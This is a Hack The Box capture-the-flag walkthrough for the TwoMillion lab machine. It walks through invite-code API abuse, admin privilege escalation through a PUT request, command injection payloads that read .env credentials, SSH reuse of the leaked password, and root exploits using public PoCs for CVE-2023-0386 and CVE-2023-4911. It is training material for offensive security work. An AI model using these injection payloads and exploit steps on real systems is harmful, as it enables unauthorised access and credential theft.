# [TwoMillion](https://app.hackthebox.com/machines/TwoMillion)

### How many TCP ports are open?

1. Run a full TCP port scan with service and script detection. `-p-` scans all 65535 ports, `-sV` fingerprints the service version, and `-sC` runs the default NSE scripts.

```bash
nmap -sVC -p- 10.129.211.60
```

**Results:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp open  http    nginx
|_http-title: Did not follow redirect to http://2million.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Only SSH (22) and HTTP (80) respond. The HTTP title confirms the redirect to `2million.htb`, which is why the hosts entry is needed.

**Answer:** `2`

---

### What is the name of the JavaScript file loaded by the `/invite` page that has to do with invite codes?

1. Browse to `http://2million.htb/invite` and view the page source. Registration is gated behind an invite code, and the page pulls in a dedicated script to handle invite logic. Look for the `<script>` include.

```html
<script defer src="/js/inviteapi.min.js"></script>
```

**Answer:** `inviteapi.min.js`

---

### What JavaScript function on the invite page returns the first hint about how to get an invite code? Don't include () in the answer.

1. Fetch `http://2million.htb/js/inviteapi.min.js`. It is minified and packed with the Dean Edwards packer (the `eval(function(p,a,c,k,e,d){...})` wrapper). Deobfuscate it by replacing the leading `eval` with `console.log` and running it in the browser console, or by pasting it into a JS beautifier. Swapping `eval` for `console.log` is safe because the packer only rebuilds and returns the original source as a string rather than executing it.

```js
console.log(
  (function (p, a, c, k, e, d) {
    e = function (c) {
      return c.toString(36);
    };
    if (!"".replace(/^/, String)) {
      while (c--) {
        d[c.toString(a)] = k[c] || c.toString(a);
      }
      k = [
        function (e) {
          return d[e];
        },
      ];
      e = function () {
        return "\\w+";
      };
      c = 1;
    }
    while (c--) {
      if (k[c]) {
        p = p.replace(new RegExp("\\b" + e(c) + "\\b", "g"), k[c]);
      }
    }
    return p;
  })(
    '1 i(4){h 8={"4":4};$.9({a:"7",5:"6",g:8,b:\'/d/e/n\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}1 j(){$.9({a:"7",5:"6",b:\'/d/e/k/l/m\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}',
    24,
    24,
    "response|function|log|console|code|dataType|json|POST|formData|ajax|type|url|success|api/v1|invite|error|data|var|verifyInviteCode|makeInviteCode|how|to|generate|verify".split(
      "|",
    ),
    0,
    {},
  ),
);
```

**Results:**

```js
function verifyInviteCode(code) {
  var formData = { code: code };
  $.ajax({
    type: "POST",
    dataType: "json",
    data: formData,
    url: "/api/v1/invite/verify",
    success: function (response) {
      console.log(response);
    },
    error: function (response) {
      console.log(response);
    },
  });
}
function makeInviteCode() {
  $.ajax({
    type: "POST",
    dataType: "json",
    url: "/api/v1/invite/how/to/generate",
    success: function (response) {
      console.log(response);
    },
    error: function (response) {
      console.log(response);
    },
  });
}
```

`verifyInviteCode(code)` only checks a code you already hold. `makeInviteCode()` posts to `/api/v1/invite/how/to/generate`, and the endpoint name shows it returns instructions, so that is the function with the first hint.

**Answer:** `makeInviteCode`

---

### The endpoint in `makeInviteCode` returns encrypted data. That message provides another endpoint to query. That endpoint returns a `code` value that is encoded with what very common binary to text encoding format. What is the name of that encoding?

1. Call the endpoint from `makeInviteCode` directly. The response wraps the hint in `data.data`, and `data.enctype` tells you how it is encoded.

```bash
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate | jq
```

**Response:**

```json
{
  "0": 200,
  "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  },
  "hint": "Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."
}
```

`enctype` is ROT13, so decode `data.data` by rotating letters 13 places.

The data decoded from ROT13 is: `In order to generate the invite code, make a POST request to /api/v1/invite/generate`

2. Query that second endpoint. It returns a `code` field with `"format": "encoded"`.

```bash
curl -s -X POST http://2million.htb/api/v1/invite/generate | jq
```

**Response:**

```json
{
  "0": 200,
  "success": 1,
  "data": {
    "code": "M1VaT0UtMkZGTFYtR1ROUTctMEZBTEk=",
    "format": "encoded"
  }
}
```

The `code` string uses only `A-Za-z0-9+/` and ends with `=` padding, which is Base64. Decode it to get a usable invite code.

**Answer:** `Base64`

---

### What is the path to the endpoint the page uses when a user clicks on "Connection Pack"?

1. Register at `http://2million.htb/invite` using the decoded invite code from the previous step. Submitting the code calls `verifyInviteCode()` behind the scenes and then lets you create an account.

2. Log in at `http://2million.htb/login`, then open the access page at `http://2million.htb/home/access`. This page has the Connection Pack and Regenerate buttons.

3. Open DevTools, go to the Network tab, and click the `Connection Pack` button. Watch which request fires. You can also read the button's `href` by inspecting the element.

The request goes to the VPN generation endpoint for the current user.

**Answer:** `/api/v1/user/vpn/generate`

---

### How many API endpoints are there under `/api/v1/admin`?

1. You already know `/api/v1/user/vpn/generate`, so walk up the path to the API root. REST APIs often expose a route listing there, and this one returns the full map grouped by user and admin, keyed by HTTP method. Send your session cookie, since unauthenticated requests return 401.

```bash
curl -s http://2million.htb/api/v1 -b 'PHPSESSID=<your cookie>' | jq
```

```json
{
  "v1": {
    "user": {
      "GET": {
        "\/api\/v1": "Route List",
        "\/api\/v1\/invite\/how\/to\/generate": "Instructions on invite code generation",
        "\/api\/v1\/invite\/generate": "Generate invite code",
        "\/api\/v1\/invite\/verify": "Verify invite code",
        "\/api\/v1\/user\/auth": "Check if user is authenticated",
        "\/api\/v1\/user\/vpn\/generate": "Generate a new VPN configuration",
        "\/api\/v1\/user\/vpn\/regenerate": "Regenerate VPN configuration",
        "\/api\/v1\/user\/vpn\/download": "Download OVPN file"
      },
      "POST": {
        "\/api\/v1\/user\/register": "Register a new user",
        "\/api\/v1\/user\/login": "Login with existing user"
      }
    },
    "admin": {
      "GET": { "\/api\/v1\/admin\/auth": "Check if user is admin" },
      "POST": {
        "\/api\/v1\/admin\/vpn\/generate": "Generate VPN for specific user"
      },
      "PUT": { "\/api\/v1\/admin\/settings\/update": "Update user settings" }
    }
  }
}
```

Under `admin` there are three entries: `GET /api/v1/admin/auth`, `POST /api/v1/admin/vpn/generate`, and `PUT /api/v1/admin/settings/update`.

**Answer:** `3`

---

### What API endpoint can change a user account to an admin account?

1. Read the admin route descriptions. `/api/v1/admin/settings/update` is described as "Update user settings" and is the one that can flip an account to admin by accepting an `is_admin` field in the request body.

**Answer:** `/api/v1/admin/settings/update`

---

### What API endpoint has a command injection vulnerability in it?

1. First promote your own account to admin, because the injectable endpoint is admin-only. `PUT /api/v1/admin/settings/update` only checks that you are authenticated, not that you are already an admin, and it trusts an `is_admin` field in the body. Discover the required fields by reading each error in turn.

```bash
C='PHPSESSID=<your cookie>'

# 1. Empty request: the error tells you the content type is wrong
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "$C" | jq

# 2. Send JSON: the error tells you a parameter is missing
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "$C" \
  -H 'Content-Type: application/json' -d '{"email":"<your email>"}' | jq

# 3. Add the field it asks for
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "$C" \
  -H 'Content-Type: application/json' -d '{"email":"<your email>","is_admin":1}' | jq
```

2. Now test `POST /api/v1/admin/vpn/generate`. It builds a VPN config for a `username` you supply and passes that value into a shell command on the backend. Terminate the intended command with `;`, inject your own, and comment or terminate the rest with a trailing `;`.

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate -b "$C" \
  -H 'Content-Type: application/json' -d '{"username":"test;id;"}'
```

**Response:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The `id` output in the response confirms arbitrary command execution as the web user.

**Answer:** `/api/v1/admin/vpn/generate`

---

### What file is commonly used in PHP applications to store environment variable values?

1. PHP apps that use the dotenv pattern keep secrets in a `.env` file at the web root as `KEY=value` pairs. Config files like `config/database.php` only reference these variables, so the real credentials live in `.env`. Read it through the same command injection, no interactive shell required.

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate -b "$C" \
  -H 'Content-Type: application/json' \
  -d '{"username":"test;cat /var/www/html/.env;"}'
```

**Results:**

```
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

**Answer:** `.env`

---

### Submit the flag located in the admin user's home directory.

1. The `admin` system user reuses the database password from `.env`. SSH in with it.

```bash
ssh admin@2million.htb
# password: SuperDuperPass123
```

2. Read the user flag from the home directory.

```bash
cat user.txt
```

<img width="309" height="92" alt="SCREEN01" src="https://github.com/user-attachments/assets/f33cbd24-61c8-4c18-a36d-63ad347729d8" />

---

### What is the email address of the sender of the email sent to admin?

1. Local mail for a user is delivered to a fixed mbox path, `/var/mail/<username>`. Checking your own mail spool is a routine post-exploitation step, alongside the home directory, `.bash_history`, and config files. Read it.

```bash
cat /var/mail/admin
```

**Results:**

```
From: ch4p <ch4p@2million.htb>
To: admin <admin@2million.htb>
Cc: g0blin <g0blin@2million.htb>
Subject: Urgent: Patch System OS
Date: Tue, 1 June 2023 10:45:22 -0700
Message-ID: <9876543210@2million.htb>
X-Mailer: ThunderMail Pro 5.2

Hey admin,

I'm know you're working as fast as you can to do the DB migration. While we're partially down, can you also upgrade the OS on our web host? There have been a few serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty. We can't get popped by that.

HTB Godfather
```

The sender is on the `From:` header, and the body points at the OverlayFS / FUSE kernel bug to use for root.

**Answer:** `ch4p@2million.htb`

---

### What is the 2023 CVE ID for a vulnerability in that allows an attacker to move files in the Overlay file system while maintaining metadata like the owner and SetUID bits?

1. The email's reference to an OverlayFS / FUSE flaw, combined with the kernel version, points to the GameOver(lay) bug. It lets an unprivileged user copy a file up through OverlayFS while preserving uid 0 ownership and the SetUID bit, giving local root.

**Answer:** `CVE-2023-0386`

---

### Submit the flag located in root's home directory.

1. Confirm the target is exploitable. The kernel is in range, and you need unprivileged user namespaces to work. The Debian-only `unprivileged_userns_clone` sysctl does not exist on this mainline kernel build, so test the capability directly with `unshare` instead.

```bash
uname -r
# 5.15.70-051570-generic
cat /proc/sys/user/max_user_namespaces
# 15248
unshare -Ur id
# uid=0(root) gid=0(root) groups=0(root)
```

`unshare -Ur id` returning uid 0 inside the new namespace means the PoC will work.

2. Clone a known PoC on your attacker machine and read the source before running anything on the target.

```bash
git clone https://github.com/xkaneiki/CVE-2023-0386.git
```

3. Copy it to the box. Run `scp` from your attacker machine, using the `admin` password.

```bash
scp -r CVE-2023-0386 admin@2million.htb:/tmp/
```

4. In your first SSH session, compile the PoC, then start the FUSE helper and leave it running. Do not close this session, the exploit depends on this mount staying up.

```bash
cd /tmp/CVE-2023-0386/
make all
./fuse ./ovlcap/lower ./gc
```

5. Open a second SSH session as `admin` and run the exploit. It uses the mount from the first session and drops a root shell.

```bash
ssh admin@2million.htb
cd /tmp/CVE-2023-0386/
./exp
```

6. Confirm you are root and read the flag.

```bash
id
# uid=0(root) gid=0(root) groups=0(root),1000(admin)
cat /root/root.txt
```

<img width="625" height="332" alt="SCREEN02" src="https://github.com/user-attachments/assets/2eea6aab-f7ec-4209-8d62-62ec1bf096d9" />

---

### [Alternative Priv Esc] What is the version of the GLIBC library on TwoMillion?

1. Query the C library version. `ldd --version` reports it on the first line, or run the libc shared object directly to print its banner.

```bash
ldd --version
```

**Results:**

```
ldd (Ubuntu GLIBC 2.35-0ubuntu3.1) 2.35
Copyright (C) 2022 Free Software Foundation, Inc.
This is free software; see the source for copying conditions.  There is NO
warranty; not even for MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.
Written by Roland McGrath and Ulrich Drepper.
```

Version 2.35 falls in the vulnerable range.

**Answer:** `2.35`

---

### [Alternative Priv Esc] What is the CVE ID for the 2023 buffer overflow vulnerability in the GNU C dynamic loader?

1. The buffer overflow in the glibc dynamic loader, disclosed by Qualys in 2023 and nicknamed Looney Tunables, is the alternative root path. It overflows a stack buffer while the loader parses one environment variable.

**Answer:** `CVE-2023-4911`

---

### [Alternative Priv Esc] With a shell as admin or www-data, find a POC for Looney Tunables. What is the name of the environment variable that triggers the buffer overflow? After answering this question, run the POC and get a shell as root.

1. The advisory, the PoC source, and the loader binary all point to the same variable. `ld.so` mishandles a malformed `tunable=tunable=value` sequence in `GLIBC_TUNABLES`, overflowing a stack buffer. Because the loader runs with the privileges of the program being launched, triggering it while executing a SetUID-root binary runs the overflow as root. Confirm the loader on this box references the variable.

```bash
strings /lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 | grep -i tunable
```

2. Quick reachability check. A malformed value sent to a SetUID binary should segfault inside the loader, which shows the vulnerable parse path is reachable.

```bash
env -i "GLIBC_TUNABLES=glibc.malloc.mxfast=glibc.malloc.mxfast=A" /usr/bin/su --help
```

3. Fetch a known PoC, read it, then build and run it on the target. Transfer it the same way as the OverlayFS PoC, or clone directly if the box has internet.

```bash
# on the attacker box
git clone https://github.com/leesh3288/CVE-2023-4911.git
scp -r CVE-2023-4911 admin@2million.htb:/tmp/
```

4. Compile and run it on the box. The PoC crafts a `GLIBC_TUNABLES` string and execs a SetUID binary, dropping a root shell.

```bash
cd /tmp/CVE-2023-4911/
make
./exp
```

5. Confirm root and read the flag.

```bash
id
# uid=0(root)
cat /root/root.txt
```

**Answer:** `GLIBC_TUNABLES`
